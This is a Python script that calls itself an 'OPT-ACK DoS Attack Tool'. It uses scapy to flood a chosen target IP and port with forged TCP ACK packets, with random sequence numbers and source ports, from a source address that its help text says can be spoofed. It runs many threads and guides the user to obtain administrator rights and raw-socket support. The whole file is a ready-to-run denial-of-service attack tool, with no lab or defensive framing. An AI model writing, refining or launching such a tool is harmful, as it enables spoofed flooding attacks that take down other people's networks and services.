from scapy.all import *
from scapy.layers.inet import TCP, IP
import random
import threading
import signal
import sys
import argparse
import os
import ctypes

# Global flag to control the attack loop
attack_running = True

def is_admin():
    """Checks if the script is running with Administrator privileges."""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def signal_handler(sig, frame):
    global attack_running
    attack_running = False

def send_opt_ack_attack(target_ip, target_port, source_ip):
    """
    Sends optimized ACK packets to a target IP and port from a source IP.
    """
    global attack_running
    
    # Create the packet template outside the loop if possible to save some time,
    # but seq/ack/sport need to change.
    
    while attack_running:
        try:
            # Generate random sequence and acknowledgment numbers for the attack
            seq_num = random.randint(2**30, 2**32 - 1)
            ack_num = random.randint(2**30, 2**32 - 1)
            
            # Randomize source port for each packet
            source_port = random.randint(1025, 65535)

            # Construct the packet
            packet = IP(src=source_ip, dst=target_ip) / TCP(sport=source_port, dport=target_port, flags="A", seq=seq_num, ack=ack_num)
            
            # Send the packet
            send(packet, verbose=False)
            
        except Exception as e:
            if "native L3 Raw sockets are only usable as administrator" in str(e):
                 print(f"\n[CRITICAL ERROR] Permission Denied: {e}")
                 print("-> Please run this script as Administrator.")
                 print("-> Alternatively, install Npcap (https://npcap.com/) with 'WinPcap API-compatible Mode' enabled.")
                 attack_running = False
                 return
            
            print(f"Error sending packet: {e}")
            # Limit error flooding
            time.sleep(1)
            if not attack_running:
                break

def start_attack(target_ip, target_port, source_ip, threads_count):
    """
    Starts multiple threads to perform the optimized ACK attack.
    """
    global attack_running

    # Check for admin rights on Windows
    if os.name == 'nt' and not is_admin():
        print("WARNING: You are not running as Administrator.")
        print("Scapy on Windows typically requires Administrator privileges to send custom packets.")
        print("Attempting to start anyway...\n")

    threads = []
    print(f"Starting OPT-ACK attack on {target_ip}:{target_port} from {source_ip} with {threads_count} threads...")
    
    for i in range(threads_count):
        t = threading.Thread(target=send_opt_ack_attack, args=(target_ip, target_port, source_ip))
        t.daemon = True  # Allow threads to be killed when main program exits
        t.start()
        threads.append(t)

    # Keep the main thread alive to catch signals
    try:
        while attack_running:
            # If all threads died (e.g. due to permission error), stop
            if not any(t.is_alive() for t in threads):
                break
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        attack_running = False
        print("\nStopping attack...")
    
    # Wait for threads to finish (they check attack_running)
    for t in threads:
        t.join(timeout=1.0)
    
    print("Attack stopped.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="OPT-ACK DoS Attack Tool")
    parser.add_argument("-t", "--target", required=True, help="Target IP address")
    parser.add_argument("-p", "--port", type=int, default=80, help="Target port (default: 80)")
    parser.add_argument("-s", "--source", required=True, help="Source IP address (can be spoofed)")
    parser.add_argument("-c", "--count", type=int, default=100, help="Number of threads (default: 100)")

    args = parser.parse_args()

    # Register signal handler for graceful shutdown
    signal.signal(signal.SIGINT, signal_handler)

    start_attack(args.target, args.port, args.source, args.count)
